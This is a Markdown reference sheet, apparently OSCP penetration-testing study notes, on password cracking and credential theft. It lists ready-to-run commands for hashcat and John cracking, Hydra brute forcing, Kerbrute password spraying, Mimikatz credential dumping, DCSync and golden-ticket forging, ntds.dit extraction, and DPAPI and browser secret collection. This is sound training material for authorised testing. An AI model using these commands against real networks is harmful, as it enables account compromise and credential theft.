---
title: Passwords and credential material
description: Commands preserved from the original reference. Replace angle-bracket
  placeholders before running; check your installed tool’s help for version-specific
  options.
tags:
  - oscp
  - reference
---

# Passwords and credential material

[[README#Practice exam workflow|Practice methodology]] · [[OSCP/Reference/00-Reference-Index|Reference index]]

Commands preserved from the original reference. Replace angle-bracket placeholders before running; check your installed tool’s help for version-specific options.

## Cracking approach

- **Online guessing** hits live systems: slow, noisy, triggers lockouts. **Offline cracking** runs against stolen hashes: stealthier and orders of magnitude faster. Prefer offline whenever you can obtain the hash.
- **ABC — Always Be Cracking.** Password reuse across users, services, and sites is common, so keep a long-running cracking job going while you work other paths.
- Build wordlists from leaked lists (SkullSecurity, CrackStation) plus site crawls (`cewl`), filter and dedupe (`pw-inspector ... | sort -u`), and consider cloud GPU cracking (AWS EC2 / NPK) for slow hashes.

## Hash formats (identify before you crack)

| Format                | Hashcat `-m`     | Notes                                                                                                                                        |
|-----------------------|------------------|----------------------------------------------------------------------------------------------------------------------------------------------|
| LM (LANMAN)           | 3000             | Unsalted; uppercased, padded to 14 chars, split into two 7-char halves, DES over constant `KGS!@#$%`. Effectively plaintext on a modern GPU. |
| NT (NTLM)             | 1000             | Unsalted MD4 of the UTF-16 password; case preserved, up to 127 chars.                                                                        |
| LANMAN C/R, NTLMv1    | 5500 (NetNTLMv1) | 16-byte hash padded to 21, split into three 7-byte DES keys encrypting the server challenge.                                                 |
| NetNTLMv2             | 5600             | Two rounds of HMAC-MD5 over username, domain, server + client challenge. Capture with Responder; crack or relay.                             |
| md5crypt `$1$`        | 500              | crypt(3), ~1,000 rounds (MD5).                                                                                                               |
| bcrypt `$2$` / `$2a$` | 3200             | Blowfish-based.                                                                                                                              |
| sha256crypt `$5$`     | 7400             | 5,000 default rounds.                                                                                                                        |
| sha512crypt `$6$`     | 1800             | 5,000 default rounds; standard modern `/etc/shadow` format.                                                                                  |

Linux `crypt(3)` hashes are salted and iterated, stored in `/etc/shadow` (readable only by UID 0 / `shadow` group). Smartcard/CAC accounts with *"Smart Card required for interactive logon"* get a static random NT hash in AD — still crackable to nothing useful, but present.

## hashcat

```bash
hashcat -m 0    md5hash /PATH/TO/WORDLIST               # crack MD5 hash
hashcat -m 100  sha1hash /PATH/TO/WORDLIST              # crack SHA1 hash
hashcat -m 1000 ntlmhash /PATH/TO/WORDLIST              # crack NTLM hash
hashcat -m 1800 sha512hash /PATH/TO/WORDLIST            # crack SHA512-crypt hash
hashcat -m 13100 kerberoast_hashes /PATH/TO/WORDLIST    # crack Kerberoast hash
hashcat -m 18200 asreproast_hashes /PATH/TO/WORDLIST    # crack AS-REP roast hash
hashcat -m 5600  netntlmv2 /PATH/TO/WORDLIST            # crack NetNTLMv2 hash
hashcat -m 3200  bcrypt /PATH/TO/WORDLIST               # crack bcrypt hash

# With rules
hashcat -m 1000 hash.txt wordlist.txt -r /usr/share/hashcat/rules/best64.rule    # crack NTLM with rule mutations
hashcat -m 3200 hash.txt -r /PATH/TO/FILE.rule                                   # crack bcrypt with custom rules

# Custom rules
echo \$1 > custom.rule                          # append 1
echo 'c' >> custom.rule                         # capitalize first
hashcat -r custom.rule --stdout wordlist.txt    # preview

# Identify hash type
hashcat --identify --user <FILE>    # identify hash mode from file

# Masks and management
hashcat -m 1000 -a 6 hash.txt wordlist.txt '?d?d?d'    # append brute (wordlist + mask); -a 7 prepends
hashcat -m 1000 -a 3 hash.txt '?u?l?l?l?l?d?d' --increment    # pure mask; ?l ?u ?d ?s ?a charsets
hashcat --show -m 1000 hash.txt                        # show already-cracked hashes (from potfile)
hashcat --restore                                      # resume an interrupted session
# While running: press 's' for status, 'p' to pause. Cracked results persist in hashcat.potfile.

# OpenSSH key
openssl pkcs8 -in id_rsa -outform DER -out key.der -nocrypt    # convert OpenSSH key for cracking
hashcat -m 16200 key.der /PATH/TO/WORDLIST                     # crack OpenSSH private key
```

## John

```bash
keepass2john <FILE>                                        # extract KeePass hash for John
ssh2john id_rsa > <FILE>                                   # extract SSH key hash for John
zip2john <FILE> > <FILE>                                   # extract ZIP hash for John
john <FILE> --wordlist=/PATH/TO/WORDLIST --format=crypt    # crack hash with wordlist
john --show <FILE>                                         # show cracked credentials
```

## Hydra

```bash
hydra <RHOST> -l <USERNAME> -P /PATH/TO/WORDLIST <PROTOCOL>                                                                 # brute force one user against a service
hydra <RHOST> -L users.txt -P passwords.txt <PROTOCOL>                                                                      # brute force users and passwords
hydra <RHOST> -l <USERNAME> -P /PATH/TO/WORDLIST http-post-form "/admin.php:username=^USER^&password=^PASS^:login_error"    # brute force HTTP form
hydra <RHOST> -l <USERNAME> -P /PATH/TO/WORDLIST http-post-form "/index.php:username=user&password=^PASS^:Login failed"     # brute force known HTTP user
hydra -L users.txt -p <PASSWORD> -m workgroup:{<DOMAIN>} <RHOST> smb2                                                       # password spray SMB2
```

## Fcrack (ZIP)

```bash
fcrackzip -u -D -p /PATH/TO/WORDLIST <FILE>.zip    # crack ZIP password with dictionary
```

## Mimikatz

```bash
privilege::debug                                                                    # enable debug privilege
sekurlsa::logonpasswords                                                            # dump logon credentials
sekurlsa::tickets /export                                                           # export Kerberos tickets
lsadump::sam                                                                        # dump local SAM hashes
lsadump::dcsync /user:<DOMAIN>\krbtgt /domain:<DOMAIN>                              # DCSync krbtgt account
kerberos::golden /user:Administrator /domain:... /sid:... /krbtgt:<HASH> /id:500    # forge golden ticket
kerberos::ptt [0;76126]-2-0-40e10000-Administrator@krbtgt-<RHOST>.LOCAL.kirbi       # pass ticket into session
token::elevate                                                                      # impersonate elevated token
vault::cred                                                                         # dump Windows Vault credentials
vault::list                                                                         # list Windows Vault entries
```

## Pypykatz

```bash
pypykatz lsa minidump lsass.dmp       # parse LSASS minidump offline
pypykatz registry --sam sam system    # parse SAM/SYSTEM hives offline
```

## Obtaining hashes

```bash
# Local SAM / registry (as SYSTEM)
run post/windows/gather/smart_hashdump                               # Meterpreter: SAM or ntds.dit from disk
# Domain controller — ntds.dit is exclusively locked; stage a copy first
ntdsutil "ac in ntds" "ifm" "cr fu c:\backup" q q                   # IFM: dump ntds.dit + SYSTEM to c:\backup
secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL                  # parse the staged copy offline
secretsdump.py <DOMAIN>/<USER>:<PASS>@<DC_IP>                       # remote DCSync (MS-DRSR), no file needed
```

Alternatives for the DC: VSS (`vssown.vbs`), `Invoke-NinjaCopy`, or diskshadow. See [[OSCP/Reference/Active-Directory#DCSync|DCSync]] and [[OSCP/Reference/Active-Directory#Volume Shadow Copy (ntds.dit)|ntds.dit via Volume Shadow Copy]].

## Group policy preferences (GPP)

```bash
python3 gpp-decrypt.py -f Groups.xml     # decrypt GPP cpassword from XML
python3 gpp-decrypt.py -c <CPASSWORD>    # decrypt raw GPP cpassword
```

## DonPAPI

```bash
DonPAPI <DOMAIN>/<USERNAME>:<PASSWORD>@<RHOST>            # collect DPAPI/browser secrets remotely
DonPAPI -local_auth <USERNAME>@<RHOST>                    # collect secrets with local auth
DonPAPI --hashes <LM>:<NT> <DOMAIN>/<USERNAME>@<RHOST>    # collect secrets using NTLM hash
```

## Kerbrute

```bash
./kerbrute userenum -d <DOMAIN> --dc <DOMAIN> /PATH/TO/USERNAMES -t 50              # enumerate valid AD users
./kerbrute passwordspray -d <DOMAIN> --dc <DOMAIN> /PATH/TO/USERNAMES <PASSWORD>    # spray one password over users
```

## LaZagne

```bash
laZagne.exe all    # dump locally stored credentials
```

## Wordlists

```bash
# CeWL
cewl -d 5 -m 3 -w wordlist.txt http://<RHOST>/index.php --with-numbers    # crawl site and build wordlist

# crunch
crunch 6 6 -t foobar%%% > wordlist                                 # generate patterned words
crunch 5 5 0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ -o wordlist.txt    # generate fixed-length charset wordlist

# CUPP (interactive)
./cupp -i    # generate targeted wordlist interactively

# Username Anarchy
./username-anarchy -f first,first.last,last,flast,f.last -i names.txt    # generate username permutations

# Add number suffixes
for i in {1..100}; do printf "Password@%d\n" $i >> wordlist.txt; done    # append numbered password candidates

# Mutate — remove number-only lines
sed -i '/^[0-9]*$/d' wordlist.txt    # remove numeric-only entries
```

## Reporting cracked passwords

```bash
pipal cracked.txt    # analyze length, patterns, and top passwords across a cracked set
```

Always redact hashes and cleartext passwords in the final report, and confirm cracked passwords are changed as part of remediation.

## Key wordlist paths

```text
/usr/share/wordlists/rockyou.txt
/usr/share/wordlists/fasttrack.txt
/usr/share/hashcat/rules/best64.rule
/usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt
/usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt
/usr/share/seclists/Passwords/xato-net-10-million-passwords-1000000.txt
```
